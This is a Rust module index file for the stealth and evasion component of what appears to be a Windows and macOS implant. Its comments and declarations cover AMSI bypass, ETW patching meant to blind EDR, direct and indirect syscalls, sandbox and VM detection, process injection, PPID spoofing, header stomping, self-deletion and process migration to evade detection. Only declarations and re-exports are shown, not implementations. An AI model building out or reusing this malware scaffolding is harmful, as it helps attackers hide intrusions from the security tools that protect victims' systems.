//! Stealth and Evasion Module
//! 
//! This module contains all anti-detection and evasion features for Windows:
//! 
//! ## Core Evasion
//! - `av_evasion` - Antivirus evasion techniques
//! - `signature_evasion` - Signature-based detection bypass
//! - `behavioral_camouflage` - Behavioral analysis evasion
//! - `evasion_controller` - Master evasion orchestrator
//! 
//! ## Detection Bypass
//! - `amsi_bypass` - AMSI (Antimalware Scan Interface) bypass
//! - `anti_vm` - Virtual machine detection
//! - `edr_checker` - EDR/AV product detection
//! 
//! ## Advanced Syscalls (EDR-Resistant)
//! - `syscalls` - Direct syscalls with SSN resolution
//! - `indirect_syscall` - Indirect syscalls via ntdll jump
//! - `etw_patcher` - ETW telemetry patching (blind EDR)
//! 
//! ## Stealth Execution
//! - `sleep_obfuscator` - Ekko sleep with memory encryption
//! - `self_deletion` - Self-delete after execution
//! 
//! ## Process Injection
//! - `process_injector` - Classic injection techniques
//! - `pool_party` - Thread pool injection (advanced)

// 
// CORE EVASION MODULES
// 
pub mod av_evasion;
pub mod signature_evasion;
pub mod behavioral_camouflage;
pub mod evasion_controller;

// 
// DETECTION BYPASS MODULES  
// 
pub mod amsi_bypass;
pub mod anti_vm;
pub mod edr_checker;
pub mod sandbox_check;

// 
// SYSCALL MODULES (EDR-Resistant)
// 
pub mod syscalls;
pub mod indirect_syscall;
pub mod etw_patcher;

// 
// STEALTH EXECUTION
// 
pub mod sleep_obfuscator;
pub mod self_deletion;
pub mod ppid_spoofer;

// 
// PROCESS INJECTION
// 
pub mod process_injector;
pub mod pool_party;
pub mod header_stomper;

// ── New: Threat Response Modules ─────────────────────────────────────────────
// EDR isolation detection + counter-response
pub mod isolation_detector;
// Direct NTAPI PID enumeration (below EDR hooks)
pub mod pid_hunter;
// Emergency process migration when detection is imminent
pub mod process_migrator;
// Watchdog is already present
pub mod watchdog;

// ── Architecture-specific: ARM64 / AArch64 syscall gate ──────────────────────
#[cfg(target_arch = "aarch64")]
pub mod syscall_aarch64;

// ── macOS: Mach-O header stomper (replaces PE stomper on macOS) ──────────────
#[cfg(target_os = "macos")]
pub mod header_stomper_macho;

// 
// RE-EXPORTS FOR CONVENIENCE
// 

// ETW Patching
pub use etw_patcher::{patch_etw, is_etw_patched, EtwPatchStatus};

// Sleep Obfuscation
pub use sleep_obfuscator::{ekko_sleep, SleepObfuscator};

// Self Deletion
pub use self_deletion::{delete_self, DeletionMethod, DeletionResult};

// Process Injection
pub use process_injector::{ProcessInjector, InjectionMethod, InjectionResult};
pub use pool_party::{PoolPartyInjector, PoolPartyVariant, PoolPartyResult};
pub use header_stomper::{stomp_self, stomp_module, is_stomped, StompResult};

// AArch64 syscall gate
#[cfg(target_arch = "aarch64")]
pub use syscall_aarch64::{init as init_aarch64_syscalls, syscall_by_name, Aarch64SyscallManager};

// macOS Mach-O stomper (present alongside PE stomper — they're OS-gated)
#[cfg(target_os = "macos")]
pub use header_stomper_macho::{
    stomp_self as stomp_self_macho,
    stomp_module as stomp_module_macho,
    is_stomped as is_stomped_macho,
};

// Indirect Syscalls
pub use indirect_syscall::{IndirectSyscallManager, SyscallInfo};

// PPID Spoofing
pub use ppid_spoofer::{PpidSpoofer, SpoofResult, spawn_under_explorer, spawn_stealth};

// Sandbox Detection
pub use sandbox_check::SandboxResult;
